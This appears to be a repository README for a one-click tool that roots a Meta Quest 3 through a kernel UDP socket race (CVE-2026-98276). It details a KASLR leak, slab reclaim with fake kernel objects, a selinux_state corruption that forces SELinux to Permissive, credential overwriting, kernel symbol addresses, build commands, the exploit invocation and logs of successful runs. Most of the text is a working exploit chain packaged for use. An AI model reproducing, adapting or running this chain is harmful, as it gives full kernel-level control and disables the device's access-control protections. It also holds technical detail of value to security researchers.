# Cranberry Quest 3 Root - CVE-2026-98276

One-click Windows flow that roots a Meta Quest 3 (`eureka`) on build
`53145330044500520` (kernel `5.10.252-ge3ce31dc3774`), installs and runs
Singularity Magisk at runtime, provides `su` from both `adb shell` and an app
UID through the in-memory `/system/bin` mirror, and leaves SELinux
`Permissive`.

The flow is runtime-only. It writes only to `/data`, `/data/local/tmp`,
`/data/adb` and tmpfs mounts. It never writes, formats, flashes, remounts or
`dd`s a partition, and never invokes `fastboot`.

## Quick start

1. Connect the Quest 3 over USB or wireless ADB, with USB debugging authorized.
2. Make sure the headset is on a fresh boot: `getenforce` must be `Enforcing`
   and no earlier probe or exploit may have run on this boot.
3. Double-click `ROOT.bat`, or run:

   ```powershell
   powershell -ExecutionPolicy Bypass -File .\src\cranberry_oneclick.ps1
   ```

`ROOT.bat` checks the device, pushes the exploit and payload, runs one filter
probe to leak the KASLR slide, runs the exploit once, waits for the on-device
Magisk payload and root session, then verifies:

- `su -c id` returns `uid=0(root) ... context=u:r:magisk:s0`
- `magiskd` is running with Singularity version `1db2ceaf:MAGISK:D (30700)`
- `/system/bin/su` and `/system/bin/magisk` are present
- the full `com.singularity.magisk` manager APK (not the 82 KB stub) is
  installed and matches the expected SHA-256
- app-UID `su` through `/data/local/tmp/asuid <manager-uid> /system/bin/su`
  returns `0`
- `getenforce` is `Permissive` and `/sys/fs/selinux/enforce` is `0`
- `rootbeer_result`, `rootbeer_payload_result` and `session.log` contain the
  expected success markers

Logs are copied to `%TEMP%\cranberry-oneclick-<timestamp>`. After any failed
probe or exploit attempt, reboot the headset before retrying.

Optional parameters for `cranberry_oneclick.ps1` are `-Serial`, `-PayloadDir`
and `-ExploitPath`. A host lock file prevents two `ROOT.bat` runs from racing.
The script also refuses to run if an exploit is already recorded for the
current boot ID, if another probe/exploit process is running, or if SELinux is
not `Enforcing` before the run.

If the headset is already rooted on the current boot, `ROOT.bat` finds that in
its first batched check and exits immediately with
`Root is already active on this boot. Nothing to do.` (about 1 s in testing).

## Speed optimizations

The host flow batches ADB work so a fresh-boot root takes roughly 10-12 s
instead of ~20 s, without relaxing any verification:

- **One precheck shell call.** Boot ID, device model, kernel, build, `id`,
  `getenforce`/raw enforce, `timeout 10 su -c id`, the previous exploit log's
  boot ID and the `ps` check are read in one `adb shell` round trip. A single
  connected Quest 3 is selected without an extra `get-state` call or
  per-device enumeration.
- **One batched staging push.** All 13 assets are pushed with one multi-source
  `adb push --sync` (with per-file fallback), renamed in place
  (`cve98276_udpwrite.exe` -> `cve98276_udpwrite`, `filterprobe2` ->
  `cve98276_filterprobe2`), made executable, and every staged file's SHA-256
  is checked against the host hashes. Unchanged files are skipped on later
  runs. The push summary uses the aggregate line, not the per-file `--sync`
  lines.
- **One merged probe call.** The single `cve98276_filterprobe2` run, its exit
  code and `logcat -b kernel -d -t 512` are fetched together. The host still
  requires the newest `Comm: cve98276_filter` `process_preds+0x6c8` WARN to be
  timestamped at or after the probe start recorded on the device.
- **One merged exploit call.** The exploit is launched with `setsid` in the
  background; the same shell call waits on-device for `CRANBERRY_PAYLOAD_DONE`
  or `EXPLOIT_RC` (900 s timeout) and prints the full exploit log. A 2 s quiet
  window (`sleep 2`) runs before the poll loop to preserve the original host
  polling delay; polling during the first seconds can perturb the
  timing-sensitive stage-1 race.
- **Batched verification.** One non-`su` shell batch returns boot ID, SELinux
  state, mirror files, `rootbeer_result`, `rootbeer_payload_result` and
  `session.log`; one `su -c` batch returns `id`, `magiskd`,
  `magisk --version`, manager path/`dumpsys` details and UID; a separate
  app-UID `asuid ... su -c 'id -u'` call proves app-UID root. The seven logs
  are copied back in one multi-file `adb pull`.
- **Payload micro-optimizations.** `singularity_magisk.sh` caches a successful
  `su -c id -u` probe (`DOMAIN_SU_OK`) so later `pm`/`dumpsys` calls skip the
  Magisk-domain round trip, and keeps the 2 s pre-`boot-complete` wait only
  when `SL_RESTART_ZYGOTE=1` restarts zygote (the default runtime flow leaves
  the running zygote alone).
- **Phase timing.** The script prints
  `timing: precheck Xs, staging Xs, probe Xs, payload Xs, verify Xs, logs Xs, total Xs`
  with the final proof.

ADB round trips per run dropped from roughly 40 to about 11.

## Verified results

Latest runs are listed first.

### Latest optimized fresh-boot run via `ROOT.bat` (11.2 s, fresh manager install)

On boot `064beb94-d59a-4222-8be2-4ca127425c37` (stock: `Enforcing`, raw `1`,
no `su`, no `magiskd`, no `/debug_ramdisk`, manager uninstalled), running
`ROOT.bat` completed end to end in 11.2 s internal / 11.6 s wall, including a
fresh Singularity Magisk manager install:

| Item | Result |
| --- | --- |
| Staging | `push --sync: 2 pushed, 11 skipped (already current)`; all 13 hashes match |
| Fresh WARN / slide | `12-26 18:02:09`, blocks `3`, `x28=0xffffffd37e6e1d38`, slide `0x1374800000` |
| Stage 1 | hit at attempt 326, slot 2, `t=130`, `elapsed_ms=620` |
| Stage 1 leak | `task=0xffffff88ac740000`, `fake_sk=0xffffff8006580980`, `block_va=0xffffff8006580000`, `fake_cred=0xffffff8006587d60` |
| Stage 2 | prep hit at attempt 333 (slot 13, `cb70=1`); final armed at 333 for `next_t=138` |
| Payload | `SESSION_RC=0`, `CRANBERRY_PAYLOAD_DONE rc=0`, `EXPLOIT_RC=0` |
| Manager install | `sl_magisk_pm=ok`; `[sl-magisk] manager not installed (com.singularity.magisk); installing` then `installed manager com.singularity.magisk` |
| Manager | `com.singularity.magisk`, versionCode `30700`, versionName `1db2ceaf`, uid `10177`, APK SHA-256 `bbf0a5ff...` |
| Root / Magisk | `magiskd=6481`, `su -c id` -> `uid=0(root) ... context=u:r:magisk:s0` |
| `/system/bin` mirror | `MOUNTED /system/bin entries=405`, `app_uid_su=0`, `app_uid_su_rc=0` |
| App-UID `su` | `/data/local/tmp/asuid 10177 ... su -c "id -u"` -> `0` |
| SELinux | `Permissive`, raw `0` during and after (`FINAL_ENFORCE=Permissive raw=0`) |
| Timing | `precheck 0.5s, staging 1.4s, probe 0.3s, payload 7.2s, verify 0.8s, logs 0.2s, total 11.2s` |

A second `ROOT.bat` invocation on the same boot printed
`Root is already active on this boot. Nothing to do.` and exited 0 in 1.28 s.

### Optimized fresh-boot run (9.9 s, manager up to date)

On boot `e8309641-3f77-4c6b-928c-110a1d3286d5` the batched flow completed in
9.9 s internal with the full manager already installed:
`x28=0xffffffe1268e1d38`, slide `0x211ca00000`; stage-1 hit at attempt 480
(slot 17, `elapsed_ms=1219`); stage-2 prep hit at attempt 505 (slot 7) and
final armed for `next_t=113`; `sl_magisk_pm=up_to_date vcode=30700 vname=1db2ceaf`;
`magiskd=6568`; `SESSION_RC=0`, `CRANBERRY_PAYLOAD_DONE rc=0`,
`EXPLOIT_RC=0`; app-UID `su` returned `0`; SELinux ended `Permissive` raw `0`.
Timing: `precheck 0.7s, staging 1.1s, probe 0.5s, payload 5.5s, verify 0.9s, logs 0.4s, total 9.9s`.

### Fresh-boot one-click run (manager installed fresh)

After rebooting a previously rooted headset to stock state (no `su`, no
`magiskd`, no `/debug_ramdisk` tmpfs, manager uninstalled, SELinux
`Enforcing`, boot ID `19e31f91-14c5-4665-92da-4c58262c4ca7`),
`src/cranberry_oneclick.ps1` completed end to end:

| Item | Result |
| --- | --- |
| Boot ID | `19e31f91-14c5-4665-92da-4c58262c4ca7` (unchanged) |
| Fresh WARN | newest `x28 = 0xffffffe847ae1d38` |
| KASLR slide | `0x283dc00000` (2 MiB aligned, same in host parser and exploit) |
| Stage 1 | hit at attempt 17, slot 4, `block_va=0xffffff884f030000` |
| Stage 1 leak | `task=0xffffff88c3a2e900`, `fake_cred=0xffffff884f037d60` |
| Stage 2 prep | hit at attempt 67, slot 14, `cb70=1` |
| Stage 2 final | armed at attempt 67 for `next_t=69`; final ran on attempt 70 |
| Payload bridge | `uid=0(root)`, `CapEff=000001ffffffffff`, `u:r:kernel:s0` |
| SELinux during/after | `Enforcing` before; `Permissive`, raw `0` during and after |
| Root session | `SESSION_RC=0`, `CRANBERRY_PAYLOAD_DONE rc=0`, `EXPLOIT_RC=0` |
| Magisk daemon | `magiskd=6852`, `ver=1db2ceaf:MAGISK:D (30700)` |
| Manager install | `sl_magisk_pm=ok`, fresh install via Magisk `su` (was absent) |
| Manager package | `com.singularity.magisk`, uid `10177`, versionCode `30700`, versionName `1db2ceaf` |
| Installed APK SHA-256 | `bbf0a5ffa7f170f0a5304facab5b3968add50101e2aff09ecc0e6c9f61580e03` |
| Host `su -c id` | `uid=0(root) ... context=u:r:magisk:s0` |
| App-UID `su` (uid 10177) | `id -u` returned `0`; `app_uid_su=0`, `app_uid_su_rc=0` |
| `/system/bin/su`, `/system/bin/magisk` | present (510,040-byte mirror entries) |
| `rootbeer_result` | `payload_rc=0`, `root_backend=magisk`, `manager=com.singularity.magisk`, `enforce_final=0` |

Key device log lines from that run:

```text
BOOT_ID actual=19e31f91-14c5-4665-92da-4c58262c4ca7 valid=true elapsed_ms=0
KASLR_LOGCAT x28=0xffffffe847ae1d38 static_ctype=0xffffffc009ee1d38 slide=0x283dc00000 valid=true
KASLR slide=0x283dc00000 source=logcat target=0xffffffe848318810 callback_stage1=0xffffffe84703fa48 ...
STAGE1_HIT att=17 t=18 enforce=1 mism=5 pid=6632 worker_tid=6639 hit_map=rings hit_slot=4 elapsed_ms=99
STAGE1_LEAK pid=6632 worker_tid=6639 task=0xffffff88c3a2e900 ... block_va=0xffffff884f030000 ... fake_cred=0xffffff884f037d60 elapsed_ms=129
STAGE2_PREP_HIT att=67 t=68 slot=14 map=rings cb70=1 cb20=false enforce=1 mism=7 elapsed_ms=178
STAGE2_FINAL_ARMED att=67 next_t=69 enforce=1 table_hash=0xffffffe8485531d0 table_hash2=0xffffff884f037d20 mask=0 hs2_count=1 hs2_lock=0 elapsed_ms=178
===== cranberry payload bridge =====
CRANBERRY_PAYLOAD_START Sat Dec 26 17:35:11 PST 2026
BRIDGE_PID=6632
uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
CapEff:	000001ffffffffff
BRIDGE_ENFORCE_RAW=0
BRIDGE_GETENFORCE=Permissive
BRIDGE_CONTEXT=u:r:kernel:s0
SESSION_RC=0
BRIDGE_ENFORCE_AFTER_RAW=0
BRIDGE_GETENFORCE_AFTER=Permissive
CRANBERRY_PAYLOAD_DONE rc=0
EXPLOIT_RC=0
```

The device log also recorded the fresh payload path:
`[sl-magisk] manager not installed (com.singularity.magisk); installing` then
`[sl-magisk] installed manager com.singularity.magisk`, followed by
`[sl-magisk] done. daemon=up ver=1db2ceaf:MAGISK:D (30700) modules=0 manager=installed`.
The root session reported `MOUNTED /system/bin entries=405`, built the
`su`/`magisk` mirror, verified `app_uid_su=0` and `zygote_su_rc=0`, and ended
with `FINAL_ENFORCE=Permissive raw=0` and `SESSION_DONE`.

### Second fresh-boot run via `ROOT.bat` (manager up to date)

After the first run completed, the headset was rebooted again. The full
manager remained installed, while root, Magisk and SELinux returned to stock
(`Enforcing`, no `su`, no `magiskd`, no `/debug_ramdisk` mount; boot ID
`58c85481-2f46-4298-a366-d16d51e2a617`). Running `ROOT.bat` itself with the
final scripts completed successfully:

| Item | Result |
| --- | --- |
| Fresh WARN / slide | `x28=0xffffffedff2e1d38`, slide `0x2df5400000` |
| Stage 1 | hit at attempt 33, slot 1 |
| Stage 2 prep | hit at attempt 71, slot 8 |
| Payload | `SESSION_RC=0`, `CRANBERRY_PAYLOAD_DONE rc=0` |
| Manager check | `sl_magisk_pm=up_to_date vcode=30700 vname=1db2ceaf` |
| Magisk daemon | `magiskd=6616`, `ver=1db2ceaf:MAGISK:D (30700)` |
| Root / app-UID `su` | `uid=0 ... context=u:r:magisk:s0`; app-UID `id -u` returned `0` |
| SELinux | `Permissive`, raw `0`, `FINAL_ENFORCE=Permissive raw=0` |

This run also verified staging cleanup after a rooted boot (root-owned files in
`/data/local/tmp` are removed before new logs are created) and the updated
payload log line showing that the `/system/bin` mirror is injected by
`session.sh` immediately after the Magisk payload returns.

### Third fresh-boot run (pre-optimization, manager up to date)

Boot `85688eb6-01e3-44db-9b6b-d68e355c2a0a` (slide `0x2972800000`, stage-1
hit at attempt 34, stage-2 prep at attempt 160) also completed with
`sl_magisk_pm=up_to_date vcode=30700 vname=1db2ceaf`, `magiskd=6607`,
`SESSION_RC=0`, `CRANBERRY_PAYLOAD_DONE rc=0` and `enforce_final=0`.

### Earlier development proof

The new stage-2 design was first proven on boot
`8b682909-28c6-49cd-896e-bf984b123ef3` (slide `0x2fe8400000`, stage-1 hit at
attempt 29, stage-2 prep hit at attempt 81, bridge `SESSION_RC=0`). That boot
also exposed the package-manager domain issue and the stub-manager fallback
described below; both were fixed and re-verified by the fresh-boot runs above.

## Repository layout

| Path | Purpose |
| --- | --- |
| `ROOT.bat` | Windows double-click wrapper |
| `src/cranberry_oneclick.ps1` | Host one-click flow and verification |
| `udpwrite.rs` | CVE-2026-98276 exploit source |
| `cve98276_udpwrite.exe` | Prebuilt aarch64 ELF exploit (516,408 bytes) |
| `payload/cranberry_payload.sh` | Bridge exec'd by the exploit |
| `payload/session.sh` | Root session, Magisk start, mirror, cleanup |
| `payload/singularity_magisk.sh` | Singularity Magisk runtime installer |
| `payload/guard.sh` | Background root/mirror guard |
| `payload/filterprobe2` | KASLR leak helper, staged as `cve98276_filterprobe2` |
| `payload/singularity-Magisk.apk` | Singularity Magisk APK (6,054,294 bytes) |
| `payload/librootbeer_su.so` | `LD_PRELOAD` FIFO ownership compatibility shim |
| `payload/asuid`, `submount`, `fixdir`, `rb_daemon`, `rb_su` | Runtime helpers |

SHA-256 values:

```text
d7093de8bf9cbd33f8bc52345cc984c1457cb4c17908b64f0df259b8d4bf912d  cve98276_udpwrite.exe
343771e9a7429ce899b42a13d004155a143fc460fdcccaeffcfca0a144013b82  payload/filterprobe2
bbf0a5ffa7f170f0a5304facab5b3968add50101e2aff09ecc0e6c9f61580e03  payload/singularity-Magisk.apk
```

The staged payload is self-contained: no external manager or companion app is
required or referenced by the on-device scripts; the manager and app-UID test
subject is `com.singularity.magisk`.

## How it works

### KASLR leak (one probe)

`payload/filterprobe2` opens tracepoint 56 with `exclude_kernel=1` and applies
malformed filters through `PERF_EVENT_IOC_SET_FILTER`. The kernel emits
`process_preds+0x6c8` WARN blocks (`Comm: cve98276_filter`) whose `x28`
register holds live `_ctype`. The host runs the helper once, parses the newest
matching WARN block from `logcat -b kernel -d`, and computes:

```text
slide = live_x28 - 0xffffffc009ee1d38
```

The slide must be 2 MiB aligned and within the calibrated range. The exploit
independently parses the newest matching WARN itself (unless an explicit
18th slide argument is supplied); the host checks that the exploit used the
same slide.

### Stage 1 - task pointer leak

The exploit triggers the CVE-2026-98276 UDP socket lifetime race and reclaims
the freed order-3 slab block with a populated `io_uring` mapping holding 26
fake `struct sock` objects and a tail of fake kernel objects. The fake
socket's `sk_data_ready` points at CFI jump-table entry 22
(`sk_stream_kill_queues`). Its queue-head WARN dumps `x19 = sk`, `x21`/`x22 =
current task` to the kernel log. The exploit reads the WARN for its CPU5
worker TID, recovers the order-3 block base from `x19 - slot*0x4c0`, and keeps
the matched `io_uring` mapping and its file descriptors alive for the rest of
the run.

The fake `proto`/`table`/`hslot`/`cred` objects live in the tail of that held
block at direct-map addresses `block_va + 0x7b80 ...`. Stage 1 uses adaptive
`D` and multi-round re-grooming (see also the `RECLAIM start` log fields).

### Stage 2 - SELinux permissive toggle and fake credentials

Stage 2 uses two separate callbacks built in fresh attempt pages and pointing
at the fake `proto`/`table` in the held stage-1 block:

1. **Prep callback.** `skc_node.pprev` at fake-sock offset `0x70` points at
   `selinux_state + 4`. The primary hlist unlink writes NULL across
   `selinux_state+4..+0xb`, clearing the lock/initialized tail bytes needed by
   the final callback.
2. **Final callback.** The fake table mask is `0` and its primary hash slot
   pointer is set to `selinux_state - 8`, so the hslot `count` is the packed
   word at `selinux_state+0` and the lock is at `selinux_state+4`. The unlink
   sets `task->real_cred` and `task->cred` to the fake cred and decrements the
   32-bit count from `0x01010001` to `0x01010000`, which clears the SELinux
   enforcing byte. The fake cred carries full capabilities
   (`CAP_FULL=0x000001ffffffffff`); the unlink corruption at `fake_cred+8` is
   overwritten by raw `setresgid(0,0,0)` and `setresuid(0,0,0)` in the CPU5
   worker.

The final callback is **one-shot**: once field `0x70` is cleared, the exploit
never retries the final callback. A second decrement would turn `0x01010000`
into `0x0100FFFF`, whose enforcing byte (`0xff`) enforces again. For the same
reason the starting state must be `Enforcing` (`0x01010001`); the host refuses
to run otherwise.

Once the worker observes uid 0, it normalizes ids, records its state, and
`execve`s `/system/bin/sh /data/local/tmp/cranberry_payload.sh` with the held
`io_uring` fds still open (so the fake tail stays allocated). The bridge
prints identity, capabilities and SELinux state, runs `session.sh`, and
prints `SESSION_RC=...` and `CRANBERRY_PAYLOAD_DONE rc=...`.

### Payload, Singularity Magisk and package-manager domain

- After the exploit's `execve`, the bridge/session shell runs as uid 0 with
  full capabilities in `u:r:kernel:s0`.
- The exploit cleared `selinux_state` by a direct memory write, so
  `servicemanager` still has its boot-time cached enforcing value and denies
  `service_manager find` for `package_service` from the kernel domain even
  though `getenforce` reports `Permissive` (`cmd: Can't find service: package`).
- Magisk `su` transitions to `u:r:magisk:s0`, where `pm`/`dumpsys` work. The
  payload scripts therefore route `pm`, `am` and `dumpsys` calls through
  `/debug_ramdisk/su` (or `/system/bin/su`) once `su -c 'id -u'` returns 0,
  with direct execution as fallback.
- `singularity_magisk.sh` verifies system partitions are read-only, extracts
  Magisk from the APK into `/data/adb/magisk`, mounts the tmpfs at
  `/debug_ramdisk`, loads the Magisk live policy, starts `magiskd` early, and
  installs/updates the full manager before the `post-fs-data` and
  `boot-complete` stages (retrying after `post-fs-data` if needed).
- `ensure_manager` checks the installed manager version. Magisk's stub APK is
  `versionCode=1` / `versionName=1.0`, while the full manager is `30700` /
  `1db2ceaf`, so a stub or outdated manager is replaced. The healthy path also
  runs `ensure_manager` before returning, so reruns repair a stub-only install.
- `session.sh` starts `rb_daemon` and the background `guard.sh`, builds an
  in-memory `/system/bin` mirror with `submount` (including `su` and `magisk`),
  verifies the mirror from the init namespace and a zygote namespace, proves
  app-UID `su`, writes `rootbeer_result`, re-checks SELinux and ends with
  `FINAL_ENFORCE=Permissive raw=0`.

### Static symbols

Live addresses are `static + slide`. Static values for
`5.10.252-ge3ce31dc3774`:

| Symbol | Static address |
| --- | --- |
| `_ctype` | `0xffffffc009ee1d38` |
| `modprobe_path + 0x80` | `0xffffffc00a718810` |
| CFI entry 22 (`sk_stream_kill_queues`) | `0xffffffc00943fa48` |
| CFI entry 62 (`udp_lib_unhash`) | `0xffffffc00943fb88` |
| `empty_zero_page` | `0xffffffc00a8fd000` |
| `init_net` | `0xffffffc00a84e840` |
| `selinux_state` | `0xffffffc00a9531d8` |
| `root_user` | `0xffffffc00a7183f8` |
| `init_groups` | `0xffffffc00a7183f0` |
| `init_user_ns` | `0xffffffc00a851318` |

For the fresh-boot run (`slide=0x283dc00000`):
`selinux_state=0xffffffe8485531d8`, `root_user=0xffffffe8483183f8`,
`init_groups=0xffffffe8483183f0`, `init_user_ns=0xffffffe848451318`.

## Build and command line

Validated with Rust `aarch64-unknown-linux-musl` and `rust-lld`:

```powershell
$t = rustc --print sysroot
$lld = "$t\lib\rustlib\x86_64-pc-windows-msvc\bin\rust-lld.exe"
rustc -O --target aarch64-unknown-linux-musl -C "linker=$lld" -C linker-flavor=ld.lld -C strip=symbols -C panic=abort udpwrite.rs -o cve98276_udpwrite.exe
```

The one-click runs:

```text
cve98276_udpwrite 1600 600 100 30000 200 20000 5000 100000 200 1 auto auto 1 1 8 1 5
```

Argument layout:

```text
max_attempts D_ns stagger_ns Tclose_ns calls lead1_ns lead2_ns extra_ns slabs first_t target callback mode warm rounds adapt adapt_win [slide]
```

- `target` and `callback` default to runtime derivation for `auto`, `derived`,
  `0` or absent; plain hexadecimal values override it.
- Optional argument 18 is an explicit KASLR slide. When omitted, the exploit
  reads the newest matching WARN from the kernel log itself. If both an
  explicit slide and logcat parsing are present and disagree, the exploit
  aborts.
- `mode=1`, `warm=1`, `rounds=8`, `adapt=1`, `adapt_win=5` are the verified
  values.

## Operational limits and safety

- **One probe and one exploit attempt per boot.** `ROOT.bat` takes a host lock
  and refuses to run if a probe/exploit is active or if `cranberry_exploit.log`
  already records the current boot ID. After any failed attempt, reboot the
  headset before retrying.
- **Start from Enforcing.** The final stage-2 decrement only produces
  `Permissive` from `0x01010001`; the script requires `getenforce=Enforcing`
  and raw `1`.
- **SELinux remains Permissive.** Nothing restores enforcing, and there is no
  transient `setenforce 1`. Scripts only re-assert permissive (`setenforce 0`
  when the raw value is not already 0).
- **Runtime-only root.** A reboot clears `/debug_ramdisk`, the `/system/bin`
  mirror, `magiskd`/`rb_daemon`/`guard.sh`, and returns SELinux to `Enforcing`.
  `/data/adb` runtime files, the staged files in `/data/local/tmp`, and the
  installed full manager app persist; rerun `ROOT.bat` after a reboot to root
  again.
- **No partition writes.** `singularity_magisk.sh` checks that `/`, `/system`,
  `/system_ext`, `/vendor`, `/product`, `/odm` and companion partitions are
  mounted read-only and refuses to run otherwise. The one-click only pushes
  files to `/data/local/tmp` and runs the runtime payload.
- **Exploit run-to-run variance.** On fresh boots the stage-1 race has landed
  at attempts 17, 33, 34, 145, 326 and 480. During development three
  consecutive fresh boots (`a69f6784-e4a5-46a9-a173-e6a6bf9dd002`,
  `b03888ed-7abe-48a8-a7a7-3abf379729a9`,
  `d4963aae-5be3-4177-885c-6878886fd201`) missed stage 1 on all 8 rounds /
  1576 attempts. The exploit still printed `ROUND_DONE round=7 ...` and
  `RECLAIM done ...` and exited `EXPLOIT_RC=0`; `STAGE1_HIT` is printed only
  when the race lands, so `EXPLOIT_RC=0` is not a success signal. The host
  requires the stage markers and `CRANBERRY_PAYLOAD_DONE`, so it fails safely
  with `FAILED: The exploit/payload did not finish or exited without its done
  marker.`, treats the boot as consumed and refuses to retry without a reboot.
  The 2 s quiet window before the on-device poll is kept to avoid perturbing
  the stage-1 race.
- **Calibration scope.** The host script refuses other devices, builds or
  kernels; the static addresses are specific to kernel
  `5.10.252-ge3ce31dc3774`.
- **Kernel log warnings.** The helper's `process_preds+0x6c8` WARN and the
  stage-1 `sk_stream_kill_queues` WARN are expected parts of the leak.
  `rb_su` may print a harmless `cannot connect to @rootbeer_daemon: Connection
  refused` line before falling back to the file socket and still returning
  root.
